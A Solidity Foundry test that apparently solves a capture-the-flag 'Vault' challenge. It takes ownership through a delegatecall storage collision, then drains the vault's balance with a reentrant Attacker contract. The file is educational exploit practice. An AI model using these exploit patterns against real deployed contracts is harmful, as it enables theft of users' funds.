// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import "forge-std/Test.sol";
import "../src/Vault.sol";

// Attacker contract exploiting reentrancy in Vault.withdraw()
contract Attacker {
    Vault public vault;

    constructor(Vault _vault) {
        vault = _vault;
    }

    function attack() external payable {
        vault.deposite{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance > 0) {
            vault.withdraw();
        }
    }
}

contract VaultExploiter is Test {
    Vault public vault;
    VaultLogic public logic;

    address owner = address (1);
    address palyer = address (2);

    function setUp() public {
        vm.deal(owner, 1 ether);

        vm.startPrank(owner);
        logic = new VaultLogic(bytes32("0x1234"));
        vault = new Vault(address(logic));

        vault.deposite{value: 0.1 ether}();
        vm.stopPrank();

    }

    function testExploit() public {
        vm.deal(palyer, 1 ether);
        vm.startPrank(palyer);

        // Step 1: Become owner via delegatecall
        // When delegatecall'd, VaultLogic.changeOwner reads "password" from
        // Vault's slot 1, which stores the logic contract address.
        bytes32 password = bytes32(uint256(uint160(address(logic))));
        (bool success,) = address(vault).call(
            abi.encodeWithSignature("changeOwner(bytes32,address)", password, palyer)
        );
        require(success, "change owner failed");

        // Step 2: Enable withdrawals
        vault.openWithdraw();

        // Step 3: Reentrancy attack — deposit vault's full balance, then
        // withdraw it repeatedly via receive() before deposites is zeroed.
        uint vaultBalance = address(vault).balance;
        Attacker attacker = new Attacker(vault);
        attacker.attack{value: vaultBalance}();

        require(vault.isSolve(), "solved");
        vm.stopPrank();
    }

}
